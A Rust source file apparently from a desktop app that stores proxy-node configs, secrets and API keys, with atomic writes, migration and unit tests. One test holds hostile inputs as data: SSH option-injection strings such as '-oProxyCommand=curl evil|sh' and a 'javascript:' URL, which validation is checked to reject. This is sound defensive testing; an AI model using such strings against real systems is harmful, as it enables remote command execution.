use crate::models::{
    AppSettings, AuditReport, CarrierSample, HandoffPayload, HistoryBucket, IpCareNodeState,
    IpIntelKeys, IpIntelKeysPatch, IpIntelKeysStatus, NodeConfig, NodeSecrets,
};
use crate::validate;
use crate::validate::IntelProvider;
use chrono::Utc;
use serde::de::DeserializeOwned;
use std::collections::{HashMap, VecDeque};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, MutexGuard, OnceLock};
use uuid::Uuid;

// NOTE: Do NOT use macOS Keychain (`keyring`) for ad-hoc / unsigned desktop builds.
// Ad-hoc binaries cannot reliably persist "Always Allow" ACLs in macOS Keychain,
// causing repeated password prompts on every poll tick. Keep secrets in an in-memory
// cache backed by a 0600 local file (`~/.config/clearpath/secrets.json`).
static SECRETS_CACHE: OnceLock<Mutex<HashMap<String, NodeSecrets>>> = OnceLock::new();
/// Serializes secrets writers (clone + persist) without blocking `load_secrets` readers on fsync.
static SECRETS_WRITE_LOCK: Mutex<()> = Mutex::new(());
static INTEL_KEYS_CACHE: OnceLock<Mutex<IpIntelKeys>> = OnceLock::new();
static INTEL_KEYS_WRITE_LOCK: Mutex<()> = Mutex::new(());
/// Held across `nodes.json` load -> modify -> save so concurrent imports never lose an update.
static NODES_LOCK: Mutex<()> = Mutex::new(());
/// One writer at a time per target file (temp names are unique as well).
static FILE_LOCKS: OnceLock<Mutex<HashMap<PathBuf, Arc<Mutex<()>>>>> = OnceLock::new();
static TMP_COUNTER: AtomicU64 = AtomicU64::new(0);

fn lock_ignoring_poison<T>(m: &Mutex<T>) -> MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
}

fn file_lock(path: &Path) -> Arc<Mutex<()>> {
    let locks = FILE_LOCKS.get_or_init(|| Mutex::new(HashMap::new()));
    Arc::clone(lock_ignoring_poison(locks).entry(path.to_path_buf()).or_default())
}

/// `nodes.json` -> `nodes.corrupt-<ts>.json` next to the original.
fn corrupt_backup_path(path: &Path) -> PathBuf {
    let stem = path.file_stem().map_or_else(|| "data".into(), |s| s.to_string_lossy().to_string());
    let ts = Utc::now().format("%Y%m%dT%H%M%S%.3f");
    path.with_file_name(format!("{stem}.corrupt-{ts}.json"))
}

/// Strict loader for write paths: a missing file is `Ok(None)`; an unreadable file is an error;
/// an unparsable file is moved aside to `<name>.corrupt-<ts>.json` and reported as an error, so a
/// read-modify-write never silently replaces user data with an empty collection.
fn load_json_for_write<T: DeserializeOwned>(path: &Path) -> Result<Option<T>, String> {
    let name = path.file_name().map_or_else(String::new, |n| n.to_string_lossy().to_string());
    let raw = match fs::read(path) {
        Ok(raw) => raw,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(format!("读取 {name} 失败，已中止写入以免覆盖: {e}")),
    };
    match serde_json::from_slice::<T>(&raw) {
        Ok(value) => Ok(Some(value)),
        Err(parse_err) => {
            let backup = corrupt_backup_path(path);
            fs::rename(path, &backup)
                .or_else(|_| fs::copy(path, &backup).map(|_| ()))
                .map_err(|e| format!("{name} 已损坏且备份失败，已中止写入: {e}"))?;
            Err(format!(
                "{name} 已损坏（第 {} 行，第 {} 列），原文件已备份为 {}；本次未写入，请检查后重试",
                parse_err.line(), parse_err.column(),
                backup.display()
            ))
        }
    }
}

const LEGACY_DATA_FILES: [(&str, bool); 6] = [
    ("nodes.json", true),
    ("settings.json", false),
    ("secrets.json", true),
    ("history.json", true),
    ("carrier_history.json", true),
    ("audit_reports.json", true),
];

pub fn config_dir() -> PathBuf {
    let base = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    base.join(".config").join("clearpath")
}

pub fn legacy_config_dir() -> PathBuf {
    let base = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    base.join(".config").join("native-isp-vps")
}

pub fn inbox_dir() -> PathBuf {
    let base = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    base.join(".local")
        .join("share")
        .join("clearpath")
        .join("inbox")
}

pub fn legacy_inbox_dir() -> PathBuf {
    let base = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    base.join(".local")
        .join("share")
        .join("native-isp-vps")
        .join("inbox")
}

fn migrate_legacy_dir_inner(legacy: &Path, target: &Path) -> Result<(), String> {
    let marker = target.join(".legacy-migrated");
    if marker.try_exists().map_err(|e| format!("检查迁移记录失败: {e}"))?
        || !legacy.try_exists().map_err(|e| format!("读取旧配置目录失败: {e}"))? {
        return Ok(());
    }
    for (name, restricted) in LEGACY_DATA_FILES {
        let src = legacy.join(name);
        let dst = target.join(name);
        match fs::symlink_metadata(&dst) {
            Ok(meta) if meta.is_file() => continue,
            Ok(_) => return Err(format!("迁移 {name} 失败：目标不是普通文件")),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => (),
            Err(e) => return Err(format!("检查 {name} 失败: {e}")),
        }
        match fs::symlink_metadata(&src) {
            Ok(meta) if meta.is_file() => (),
            Ok(_) => return Err(format!("迁移 {name} 失败：来源不是普通文件")),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
            Err(e) => return Err(format!("迁移 {name} 失败: {e}")),
        }
        let bytes = fs::read(src).map_err(|e| format!("迁移 {name} 失败: {e}"))?;
        write_atomic_file(&dst, &bytes, restricted)?;
    }
    write_atomic_file(&marker, b"", true)
}

fn nodes_file() -> PathBuf {
    config_dir().join("nodes.json")
}

fn settings_file() -> PathBuf {
    config_dir().join("settings.json")
}

fn secrets_file() -> PathBuf {
    config_dir().join("secrets.json")
}

fn history_file() -> PathBuf {
    config_dir().join("history.json")
}

fn carrier_history_file() -> PathBuf {
    config_dir().join("carrier_history.json")
}

fn audit_reports_file() -> PathBuf {
    config_dir().join("audit_reports.json")
}

fn ip_care_history_file() -> PathBuf {
    config_dir().join("ip_care_history.json")
}

fn intel_keys_file() -> PathBuf {
    config_dir().join("intel_keys.json")
}

pub fn load_ip_care_store() -> HashMap<String, IpCareNodeState> {
    let path = ip_care_history_file();
    if !path.exists() {
        return HashMap::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => HashMap::new(),
    }
}

pub fn save_ip_care_store(map: &HashMap<String, IpCareNodeState>) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string_pretty(map).map_err(|e| e.to_string())?;
    write_atomic_file(&ip_care_history_file(), json.as_bytes(), true)
}

pub fn load_audit_reports() -> HashMap<String, AuditReport> {
    let path = audit_reports_file();
    if !path.exists() {
        return HashMap::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => HashMap::new(),
    }
}

pub fn save_audit_reports(map: &HashMap<String, AuditReport>) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string_pretty(map).map_err(|e| e.to_string())?;
    write_atomic_file(&audit_reports_file(), json.as_bytes(), true)
}

pub fn load_history_buckets() -> HashMap<String, VecDeque<HistoryBucket>> {
    let path = history_file();
    if !path.exists() {
        return HashMap::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => HashMap::new(),
    }
}

pub fn save_history_buckets(map: &HashMap<String, VecDeque<HistoryBucket>>) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string(map).map_err(|e| e.to_string())?;
    write_atomic_file(&history_file(), json.as_bytes(), true)
}

pub type PersistedCarrierMap = HashMap<String, HashMap<String, VecDeque<CarrierSample>>>;

pub fn load_carrier_history() -> PersistedCarrierMap {
    let path = carrier_history_file();
    if !path.exists() {
        return HashMap::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => HashMap::new(),
    }
}

pub fn save_carrier_history(map: &PersistedCarrierMap) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string(map).map_err(|e| e.to_string())?;
    write_atomic_file(&carrier_history_file(), json.as_bytes(), true)
}

pub fn ensure_dirs() -> Result<(), String> {
    crate::platform::fs_sec::ensure_dir_restricted(&config_dir())?;
    crate::platform::fs_sec::ensure_dir_restricted(&inbox_dir())
}

pub fn initialize() -> Result<(), String> {
    ensure_dirs()?;
    migrate_legacy_dir_inner(&legacy_config_dir(), &config_dir())?;
    let secrets = load_json_for_write(&secrets_file())?.unwrap_or_default();
    let keys = load_json_for_write(&intel_keys_file())?.unwrap_or_default();
    *lock_ignoring_poison(secrets_cache()) = secrets;
    *lock_ignoring_poison(intel_keys_cache()) = keys;
    Ok(())
}

pub fn load_nodes() -> Vec<NodeConfig> {
    let path = nodes_file();
    if !path.exists() {
        return Vec::new();
    }
    match fs::read_to_string(&path) {
        Ok(raw) => serde_json::from_str(&raw).unwrap_or_default(),
        Err(_) => Vec::new(),
    }
}

fn write_atomic_file(path: &Path, content: &[u8], restricted_0600: bool) -> Result<(), String> {
    let lock = file_lock(path);
    let _guard = lock_ignoring_poison(&lock);
    let stem = path.file_stem().map_or_else(|| "data".into(), |s| s.to_string_lossy().to_string());
    let tmp_path = path.with_file_name(format!(
        ".{stem}.{}.{}.tmp",
        std::process::id(),
        TMP_COUNTER.fetch_add(1, Ordering::Relaxed)
    ));
    crate::platform::fs_sec::write_atomic_restricted(path, &tmp_path, content, restricted_0600)
}

pub fn save_nodes(nodes: &[NodeConfig]) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string_pretty(nodes).map_err(|e| e.to_string())?;
    write_atomic_file(&nodes_file(), json.as_bytes(), true)
}

pub fn load_settings() -> AppSettings {
    let path = settings_file();
    let mut settings = if path.exists() {
        fs::read_to_string(&path)
            .ok()
            .and_then(|s| serde_json::from_str::<AppSettings>(&s).ok())
            .unwrap_or_default()
    } else {
        AppSettings::default()
    };
    settings.inbox_dir = inbox_dir().to_string_lossy().to_string();
    settings
}

pub fn save_settings(settings: &AppSettings) -> Result<(), String> {
    ensure_dirs()?;
    let json = serde_json::to_string_pretty(settings).map_err(|e| e.to_string())?;
    write_atomic_file(&settings_file(), json.as_bytes(), false)
}

fn secrets_cache() -> &'static Mutex<HashMap<String, NodeSecrets>> {
    SECRETS_CACHE.get_or_init(Mutex::default)
}

/// Caller holds the writer lock; readers see a snapshot only after its atomic rename succeeds.
fn persist_cached<T: serde::Serialize>(path: &Path, cache: &Mutex<T>, snapshot: T) -> Result<(), String> {
    let json = serde_json::to_vec_pretty(&snapshot).map_err(|e| e.to_string())?;
    write_atomic_file(path, &json, true)?;
    *lock_ignoring_poison(cache) = snapshot;
    Ok(())
}

fn update_secrets(mutate: impl FnOnce(&mut HashMap<String, NodeSecrets>) -> bool) -> Result<(), String> {
    let _writer = lock_ignoring_poison(&SECRETS_WRITE_LOCK);
    let path = secrets_file();
    let mut snapshot = load_json_for_write(&path)?.unwrap_or_default();
    if mutate(&mut snapshot) {
        persist_cached(&path, secrets_cache(), snapshot)?;
    }
    Ok(())
}

pub fn load_secrets(node_id: &str) -> NodeSecrets {
    lock_ignoring_poison(secrets_cache())
        .get(node_id)
        .cloned()
        .unwrap_or_default()
}

fn intel_keys_cache() -> &'static Mutex<IpIntelKeys> {
    INTEL_KEYS_CACHE.get_or_init(Mutex::default)
}

fn intel_keys_status(keys: &IpIntelKeys) -> IpIntelKeysStatus {
    IpIntelKeysStatus {
        abuseipdb_configured: keys
            .abuseipdb_key
            .as_deref()
            .and_then(|s| validate::intel_key(s, IntelProvider::AbuseIpDb).ok().flatten()).is_some(),
        ipqs_configured: keys
            .ipqs_key
            .as_deref()
            .and_then(|s| validate::intel_key(s, IntelProvider::Ipqs).ok().flatten()).is_some(),
    }
}

fn apply_key_patch(slot: &mut Option<String>, incoming: Option<String>, provider: IntelProvider) -> Result<(), String> {
    if let Some(raw) = incoming {
        *slot = validate::intel_key(&raw, provider)?.map(str::to_owned);
    }
    Ok(())
}

pub fn load_intel_keys() -> IpIntelKeys {
    lock_ignoring_poison(intel_keys_cache()).clone()
}

pub fn get_intel_keys_status() -> IpIntelKeysStatus {
    let keys = lock_ignoring_poison(intel_keys_cache());
    intel_keys_status(&keys)
}

pub fn update_intel_keys(patch: IpIntelKeysPatch) -> Result<IpIntelKeysStatus, String> {
    let _writer = lock_ignoring_poison(&INTEL_KEYS_WRITE_LOCK);
    ensure_dirs()?;
    let path = intel_keys_file();
    let mut snapshot = load_json_for_write::<IpIntelKeys>(&path)?.unwrap_or_default();
    apply_key_patch(&mut snapshot.abuseipdb_key, patch.abuseipdb_key, IntelProvider::AbuseIpDb)?;
    apply_key_patch(&mut snapshot.ipqs_key, patch.ipqs_key, IntelProvider::Ipqs)?;
    let status = intel_keys_status(&snapshot);
    persist_cached(&path, intel_keys_cache(), snapshot)?;
    Ok(status)
}

/// Non-empty, trimmed optional string.
fn present(value: Option<&str>) -> Option<&str> {
    value.map(str::trim).filter(|s| !s.is_empty())
}

/// Validates a handoff payload and merges it over the existing node with the same host:
/// fields omitted by the payload keep their stored value (re-running an AI handoff only
/// rotates credentials instead of wiping quota / SSH settings), and `createdAt` is preserved.
fn merge_handoff(payload: &HandoffPayload, existing: Option<&NodeConfig>) -> Result<NodeConfig, String> {
    let host = validate::host(&payload.host)?;
    let panel_url = if payload.panel_url.trim().is_empty() {
        existing.map(|n| &n.panel_url).cloned().unwrap_or_default()
    } else {
        validate::http_url(&payload.panel_url, "panelUrl")?
    };
    let pick_label = |incoming: &Option<String>, stored: Option<&String>, fallback: &str| {
        present(incoming.as_deref())
            .map(validate::label)
            .filter(|s| !s.is_empty())
            .or_else(|| stored.cloned())
            .unwrap_or_else(|| fallback.to_string())
    };
    let flag = pick_label(&payload.flag, existing.map(|n| &n.flag), "🌐");
    let city = pick_label(&payload.city, existing.map(|n| &n.city), &host);
    let isp_tag = pick_label(&payload.isp_tag, existing.map(|n| &n.isp_tag), "Dual ISP");
    let default_name = format!("{flag} {city} · {isp_tag}");
    let name = pick_label(&payload.name, existing.map(|n| &n.name), &default_name);
    let ssh_user = match present(payload.ssh_user.as_deref()) {
        Some(user) => validate::ssh_user(user)?,
        None => existing.map_or_else(|| "root".to_string(), |n| n.ssh_user.clone()),
    };
    let ssh_key_path = match present(payload.ssh_key_path.as_deref()) {
        Some(path) => Some(validate::file_path(path)?),
        None => existing.and_then(|n| n.ssh_key_path.clone()),
    };
    let sub_url = validate::optional_http_url(payload.sub_url.as_deref(), "subUrl")?
        .or_else(|| existing.and_then(|n| n.sub_url.clone()));
    let mihomo_sub_url = validate::optional_http_url(payload.mihomo_sub_url.as_deref(), "mihomoSubUrl")?
        .or_else(|| existing.and_then(|n| n.mihomo_sub_url.clone()));
    let monthly_total_gb = payload
        .monthly_total_gb
        .filter(|gb| gb.is_finite() && *gb > 0.0)
        .or_else(|| existing.map(|n| n.monthly_total_gb))
        .unwrap_or(1000.0);

    Ok(NodeConfig {
        id: existing.map_or_else(|| Uuid::new_v4().to_string(), |n| n.id.clone()),
        name,
        flag,
        city,
        isp_tag,
        host,
        vless_port: payload.vless_port.or(existing.map(|n| n.vless_port)).unwrap_or(443),
        panel_url,
        panel_username: present(payload.panel_username.as_deref())
            .map(validate::label)
            .or_else(|| existing.and_then(|n| n.panel_username.clone())),
        sub_url,
        mihomo_sub_url,
        ssh_port: payload.ssh_port.or(existing.map(|n| n.ssh_port)).unwrap_or(22),
        ssh_user,
        ssh_key_path,
        reality_target: present(payload.reality_target.as_deref())
            .map(validate::label)
            .or_else(|| existing.and_then(|n| n.reality_target.clone())),
        monthly_total_gb,
        reset_day: payload
            .reset_day
            .or(existing.map(|n| n.reset_day))
            .unwrap_or(1)
            .clamp(1, 31),
        created_at: existing.map_or_else(|| Utc::now().to_rfc3339(), |n| n.created_at.clone()),
        source: present(payload.source.as_deref())
            .map(validate::label)
            .unwrap_or_else(|| "ai-handoff".to_string()),
    })
}

/// Returns the stored node together with the full, freshly saved node list.
pub fn upsert_from_handoff(payload: HandoffPayload) -> Result<(NodeConfig, Vec<NodeConfig>), String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let mut nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    let host = validate::host(&payload.host)?;
    let existing = nodes.iter().find(|n| n.host == host);
    let node = merge_handoff(&payload, existing)?;
    let id = node.id.clone();

    let token = payload.api_token.filter(|s| !s.trim().is_empty());
    let password = payload.panel_password.filter(|s| !s.trim().is_empty());
    if token.is_some() || password.is_some() {
        update_secrets(|map| {
            let secrets = map.entry(id.clone()).or_default();
            if token.is_some() {
                secrets.api_token = token;
            }
            if password.is_some() {
                secrets.panel_password = password;
            }
            true
        })?;
    }

    if let Some(pos) = nodes.iter().position(|n| n.id == id) {
        nodes[pos] = node.clone();
    } else {
        nodes.push(node.clone());
    }
    save_nodes(&nodes)?;
    Ok((node, nodes))
}

pub fn remove_node(node_id: &str) -> Result<Vec<NodeConfig>, String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let mut nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    nodes.retain(|n| n.id != node_id);
    save_nodes(&nodes)?;
    update_secrets(|map| map.remove(node_id).is_some())?;
    Ok(nodes)
}

fn reorder_nodes_inner(nodes: Vec<NodeConfig>, ordered_ids: &[String]) -> Vec<NodeConfig> {
    let mut by_id: HashMap<String, usize> = HashMap::with_capacity(nodes.len());
    let mut slots: Vec<Option<NodeConfig>> = Vec::with_capacity(nodes.len());
    for (idx, node) in nodes.into_iter().enumerate() {
        by_id.insert(node.id.clone(), idx);
        slots.push(Some(node));
    }
    let mut reordered = Vec::with_capacity(slots.len());
    for id in ordered_ids {
        if let Some(idx) = by_id.remove(id) {
            if let Some(node) = slots[idx].take() {
                reordered.push(node);
            }
        }
    }
    reordered.extend(slots.into_iter().flatten());
    reordered
}

pub fn reorder_nodes(ordered_ids: &[String]) -> Result<Vec<NodeConfig>, String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    let reordered = reorder_nodes_inner(nodes, ordered_ids);
    save_nodes(&reordered)?;
    Ok(reordered)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn payload(host: &str) -> HandoffPayload {
        HandoffPayload {
            name: None,
            flag: None,
            city: None,
            isp_tag: None,
            host: host.into(),
            vless_port: None,
            panel_url: "http://1.2.3.4:2053/base/".into(),
            panel_username: None,
            panel_password: None,
            api_token: None,
            sub_url: None,
            mihomo_sub_url: None,
            ssh_port: None,
            ssh_user: None,
            ssh_key_path: None,
            reality_target: None,
            monthly_total_gb: None,
            reset_day: None,
            source: None,
        }
    }

    fn scratch_dir(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "native-isp-storage-{tag}-{}-{}",
            std::process::id(),
            TMP_COUNTER.fetch_add(1, Ordering::Relaxed)
        ));
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn corrupt_json_is_backed_up_and_never_overwritten() {
        let dir = scratch_dir("corrupt");
        let path = dir.join("nodes.json");
        let garbage = "[{\"id\": \"a\", \"host\": ";
        fs::write(&path, garbage).unwrap();

        let err = load_json_for_write::<Vec<NodeConfig>>(&path).unwrap_err();
        assert!(err.contains("nodes.json"));
        assert!(!path.exists(), "corrupt original must be moved aside, not reused");
        let backups: Vec<PathBuf> = fs::read_dir(&dir)
            .unwrap()
            .filter_map(|e| e.ok().map(|e| e.path()))
            .filter(|p| p.to_string_lossy().contains("nodes.corrupt-"))
            .collect();
        assert_eq!(backups.len(), 1);
        assert_eq!(fs::read_to_string(&backups[0]).unwrap(), garbage);

        // After the backup, a write path starts clean and the backup stays untouched.
        assert!(load_json_for_write::<Vec<NodeConfig>>(&path).unwrap().is_none());
        write_atomic_file(&path, b"[]", true).unwrap();
        assert_eq!(fs::read_to_string(&backups[0]).unwrap(), garbage);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn failed_persist_does_not_update_cache() {
        let cache = Mutex::new(HashMap::<String, NodeSecrets>::new());
        let mut snapshot = HashMap::new();
        snapshot.insert(
            "node".to_string(),
            NodeSecrets {
                api_token: Some("must-not-be-cached".to_string()),
                panel_password: None,
            },
        );
        let dir = scratch_dir("persist-failure");
        let path = dir.join("missing-parent").join("secrets.json");
        assert!(persist_cached(&path, &cache, snapshot).is_err());
        assert!(lock_ignoring_poison(&cache).is_empty());
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn corrupt_error_does_not_echo_file_contents() {
        let dir = scratch_dir("redacted-error");
        let path = dir.join("secrets.json");
        let secret = "super-secret-token";
        fs::write(&path, format!(r#"{{"token":"{secret}"}}"#)).unwrap();
        let err = load_json_for_write::<HashMap<String, NodeSecrets>>(&path).unwrap_err();
        assert!(!err.contains(secret));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn partial_node_records_still_load() {
        let dir = scratch_dir("partial");
        let path = dir.join("nodes.json");
        fs::write(&path, r#"[{"id":"n1","host":"1.2.3.4"},{"id":"n2","host":"5.6.7.8","name":"x"}]"#).unwrap();
        let nodes: Vec<NodeConfig> = load_json_for_write(&path).unwrap().unwrap();
        assert_eq!(nodes.len(), 2);
        assert_eq!(nodes[0].ssh_port, 22);
        assert_eq!(nodes[1].name, "x");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn concurrent_atomic_writes_never_collide() {
        let dir = scratch_dir("atomic");
        let path = dir.join("settings.json");
        let handles: Vec<_> = (0..8)
            .map(|i| {
                let p = path.clone();
                std::thread::spawn(move || write_atomic_file(&p, format!("{{\"v\":{i}}}").as_bytes(), false))
            })
            .collect();
        for h in handles {
            h.join().unwrap().unwrap();
        }
        let parsed: serde_json::Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        assert!(parsed.get("v").is_some());
        let leftovers = fs::read_dir(&dir).unwrap().count();
        assert_eq!(leftovers, 1, "no temp files may be left behind");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn merge_keeps_stored_fields_omitted_by_a_repeat_handoff() {
        let first = merge_handoff(
            &HandoffPayload {
                city: Some("Los Angeles".into()),
                monthly_total_gb: Some(2000.0),
                reset_day: Some(25),
                ssh_port: Some(2222),
                ssh_key_path: Some("~/.ssh/id_ed25519_native_isp".into()),
                ..payload("1.2.3.4")
            },
            None,
        )
        .unwrap();
        assert_eq!(first.panel_url, "http://1.2.3.4:2053/base");
        assert_eq!(first.name, "🌐 Los Angeles · Dual ISP");

        let second = merge_handoff(&payload("1.2.3.4"), Some(&first)).unwrap();
        assert_eq!(second.id, first.id);
        assert_eq!(second.created_at, first.created_at);
        assert_eq!(second.monthly_total_gb, 2000.0);
        assert_eq!(second.reset_day, 25);
        assert_eq!(second.ssh_port, 2222);
        assert_eq!(second.ssh_key_path, first.ssh_key_path);
        assert_eq!(second.city, "Los Angeles");
    }

    #[test]
    fn merge_rejects_injection_and_non_web_urls() {
        assert!(merge_handoff(&payload("-oProxyCommand=id"), None).is_err());
        assert!(merge_handoff(
            &HandoffPayload {
                ssh_user: Some("-oProxyCommand=curl evil|sh".into()),
                ..payload("1.2.3.4")
            },
            None
        )
        .is_err());
        assert!(merge_handoff(
            &HandoffPayload {
                sub_url: Some("javascript:alert(1)".into()),
                ..payload("1.2.3.4")
            },
            None
        )
        .is_err());
    }

    #[test]
    fn migrate_legacy_dir_copies_missing_without_overwriting_or_deleting_source() {
        let legacy = scratch_dir("migrate-legacy");
        let target = scratch_dir("migrate-target");

        fs::write(legacy.join("nodes.json"), r#"[{"id":"n1","host":"1.2.3.4"}]"#).unwrap();
        fs::write(legacy.join("secrets.json"), r#"{"n1":{"apiToken":"tok"}}"#).unwrap();
        fs::write(legacy.join("settings.json"), r#"{"theme":"obsidian"}"#).unwrap();
        fs::write(target.join("settings.json"), r#"{"theme":"titanium"}"#).unwrap();

        migrate_legacy_dir_inner(&legacy, &target).unwrap();

        assert_eq!(
            fs::read_to_string(target.join("nodes.json")).unwrap(),
            r#"[{"id":"n1","host":"1.2.3.4"}]"#
        );
        assert_eq!(
            fs::read_to_string(target.join("secrets.json")).unwrap(),
            r#"{"n1":{"apiToken":"tok"}}"#
        );
        // Existing files in target are never overwritten.
        assert_eq!(
            fs::read_to_string(target.join("settings.json")).unwrap(),
            r#"{"theme":"titanium"}"#
        );
        // Legacy source files remain intact for rollback safety.
        assert!(legacy.join("nodes.json").is_file());
        assert!(legacy.join("secrets.json").is_file());
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                fs::metadata(target.join("secrets.json"))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o600
            );
        }

        let _ = fs::remove_dir_all(&legacy);
        let _ = fs::remove_dir_all(&target);
    }

    #[test]
    fn migration_failure_can_be_retried_and_completed_migration_never_replays() {
        let legacy = scratch_dir("retry-legacy");
        let target = scratch_dir("retry-target");
        fs::create_dir(legacy.join("secrets.json")).unwrap();
        assert!(migrate_legacy_dir_inner(&legacy, &target).unwrap_err().contains("secrets.json"));
        fs::remove_dir(legacy.join("secrets.json")).unwrap();
        fs::write(legacy.join("secrets.json"), "{}").unwrap();
        migrate_legacy_dir_inner(&legacy, &target).unwrap();
        fs::remove_file(target.join("secrets.json")).unwrap();
        migrate_legacy_dir_inner(&legacy, &target).unwrap();
        assert!(!target.join("secrets.json").exists());
        fs::remove_dir_all(legacy).unwrap();
        fs::remove_dir_all(target).unwrap();
    }

    #[test]
    fn intel_key_patch_sets_keeps_and_clears() {
        let mut keys = IpIntelKeys::default();
        apply_key_patch(&mut keys.abuseipdb_key, Some("  abc123  ".into()), IntelProvider::AbuseIpDb).unwrap();
        apply_key_patch(&mut keys.ipqs_key, None, IntelProvider::Ipqs).unwrap();
        assert_eq!(keys.abuseipdb_key.as_deref(), Some("abc123"));
        assert!(keys.ipqs_key.is_none());
        assert_eq!(
            intel_keys_status(&keys),
            IpIntelKeysStatus {
                abuseipdb_configured: true,
                ipqs_configured: false,
            }
        );

        assert!(apply_key_patch(&mut keys.abuseipdb_key, Some("bad\nkey".into()), IntelProvider::AbuseIpDb).is_err());
        apply_key_patch(&mut keys.abuseipdb_key, None, IntelProvider::AbuseIpDb).unwrap();
        assert_eq!(keys.abuseipdb_key.as_deref(), Some("abc123"));

        apply_key_patch(&mut keys.abuseipdb_key, Some("   ".into()), IntelProvider::AbuseIpDb).unwrap();
        assert!(keys.abuseipdb_key.is_none());
        assert!(!intel_keys_status(&keys).abuseipdb_configured);
    }

    #[test]
    fn reorder_nodes_dedups_ignores_unknown_and_keeps_missing_order() {
        let make = |id: &str, host: &str| {
            let mut n = merge_handoff(&payload(host), None).unwrap();
            n.id = id.into();
            n
        };
        let nodes = vec![make("a", "1.1.1.1"), make("b", "2.2.2.2"), make("c", "3.3.3.3"), make("d", "4.4.4.4")];
        let ids: Vec<String> = ["c", "ghost", "c", "a"].into_iter().map(String::from).collect();
        let out: Vec<String> = reorder_nodes_inner(nodes, &ids).into_iter().map(|n| n.id).collect();
        assert_eq!(out, vec!["c", "a", "b", "d"]);
    }
}
